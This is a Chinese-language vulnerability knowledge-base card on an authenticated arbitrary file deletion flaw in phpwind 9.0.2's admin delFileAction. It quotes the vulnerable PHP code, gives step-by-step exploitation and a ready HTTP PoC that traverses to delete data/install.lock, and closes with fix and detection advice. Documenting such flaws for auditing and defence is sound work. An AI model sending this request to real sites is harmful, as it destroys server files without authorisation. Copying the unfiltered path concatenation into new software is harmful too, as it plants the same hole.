---
id: web-php-phpwind902-appcenter-delfile-arbitrary-file-delete
title: phpwind 9.0.2 后台 appcenter delFile 任意文件删除：file 参数无过滤直拼 ATTACH_PATH，file=/../data/install.lock 穿越删除
type: scenario
domain: web
path: web/php
technique: phpwind-appcenter-delfile-attach-path-traversal
tags:
- php
- phpwind
- arbitrary-file-delete
- path-traversal
- admin
- cms
- source-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: phpwind 9.0.2
verification:
  verified_by: V1370
  verified_at: '2026-12-18T17:45:29+08:00'
  notes: 已对照原文及 9 张图核对：AppController::delFileAction 182-188 行源码、file_exists(ATTACH_PATH . $file) 与 WindFile::del 直拼、Burp 图 dump 出 /Users/CoolCat/php/attachment/../data/tmp/1547724872/6d6b286edc6bed5.zip、admin_log 见 file deleted 该 zip、正文 PoC file=/../data/install.lock 均一致；已按截图把利用步骤 3 的 admin_log 路径由 install.lock 修正为实际截图的 data/tmp/1547724872/6d6b286edc6bed5.zip 并注明正文 PoC 另用 install.lock（同步 staging 草稿）；affected_versions=phpwind 9.0.2 有标题/后台截图依据；与同文 batchdelete 卡不同入口与 sink，非同链重复
url: /docs/web/php/web-php-phpwind902-appcenter-delfile-arbitrary-file-delete/
draft: false
kb_aliases:
- phpwind 9.0.2 任意文件删除
- AppController delFileAction
- ATTACH_PATH 路径穿越
- delFile file=/../data/install.lock
- WindFile::del 任意文件
---

## 一句话结论

phpwind 9.0.2 后台应用中心 `AppController::delFileAction()`（AppController.php 182-188 行）取 POST `file` 后仅 `file_exists(ATTACH_PATH . $file)` 成立就 `WindFile::del(ATTACH_PATH . $file)`，全程无过滤；`ATTACH_PATH` 为站点根下 `attachment/`，提交 `file=/../data/install.lock` 拼出 `<webroot>/attachment/../data/install.lock` 即可删除服务器任意已存在文件。

## 原理

- 源码：

```php
public function delFileAction() {
    $file = $this->getInput('file', 'post');
    if ($file && file_exists(ATTACH_PATH . $file)) {
        WindFile::del(ATTACH_PATH . $file);
    }
    $this->showMessage('success');
}
```

- 没有 `escapePath`、没有路径归一化，`$file` 原样拼接。`ATTACH_PATH` 指向根目录下的 `attachment/`。
- **开发拼接错误**：该功能原本期望 `$file` 是根目录 `data/tmp/` 里的文件，但代码却拼 `ATTACH_PATH`（`attachment/`），正常调用凑不出真实路径（原文 dump 出 `${ATTACH_PATH}.${file}` = `/Users/CoolCat/php/attachment/../data/tmp/1547724872/6d6b286edc6bed5.zip`），功能对用户约等于不可用；反过来，攻击者在 `file` 前加 `/../` 就能让 `attachment/` 被穿越，`file_exists` 校验和 `WindFile::del` 都作用到目标文件上。
- `file_exists` 要求目标路径真实存在，因此需要先知道/猜测文件路径（常见如 `data/install.lock`）。

## 触发条件

- phpwind 9.0.2 后台管理员会话（`csrf_token` + `9ef_AdminUser`）。
- 目标文件在服务器上存在且 Web 用户对其有删除权限。

## 利用步骤

1. 登录后台，取 `csrf_token`。
2. POST `/admin.php?m=appcenter&c=app&a=delFile`，`file=/../<相对 attachment 的路径>`，例如 `file=/../data/install.lock`。
3. 响应 `showMessage('success')`；原文截图中 Burp 实测请求为 `file=/../data/tmp/1547724872/6d6b286edc6bed5.zip`，回显 dump 出 `string(73) "/Users/CoolCat/php/attachment/../data/tmp/1547724872/6d6b286edc6bed5.zip"`，`admin_log` 记录 `file deleted: /Users/CoolCat/php/data/tmp/1547724872/6d6b286edc6bed5.zip`；正文 PoC 另以 `file=/../data/install.lock` 为例。
4. 按目标替换路径扩展（删锁文件、配置、缓存等）。

## PoC

```http
POST /admin.php?m=appcenter&c=app&a=delFile HTTP/1.1
Host: 127.0.0.1
Cookie: 9ef_AdminUser=<管理员会话>; PHPSESSID=<...>; csrf_token=bfe6c3a5c955a11a
Content-Type: application/x-www-form-urlencoded

csrf_token=bfe6c3a5c955a11a&file=/../data/install.lock
```

## 变体与关联

- 同 CMS 任意文件夹删除（backup batchdelete / appcenter delFolder）：[[web-php-phpwind902-backup-batchdelete-folder-traversal]]。
- 同类附件路径拼接穿越删除：[[web-php-wuzhicms-attachment-del-url-arbitrary-file-delete]]、[[web-php-weengine-category-icon-file-delete]]、[[web-php-xdcms-data-delete-path-traversal-unlink-dir]]。
- 修复（原文说法）：可把第 185 行中的 `ATTACH_PATH .` 删掉；更稳妥是对 `$file` 做 basename/realpath 校验并限制在 `data/tmp` 下。

## 检测与防御

- 修复：`$file` 做路径归一化并校验仍在允许目录内；禁止 `..`；`realpath` 后确认前缀。
- 检测：admin_log 中 `file deleted` 路径含 `../`；`delFile` 请求的 `file` 含 `..`。
- 加固：后台操作审计与最小权限；对删除类接口加二次确认。
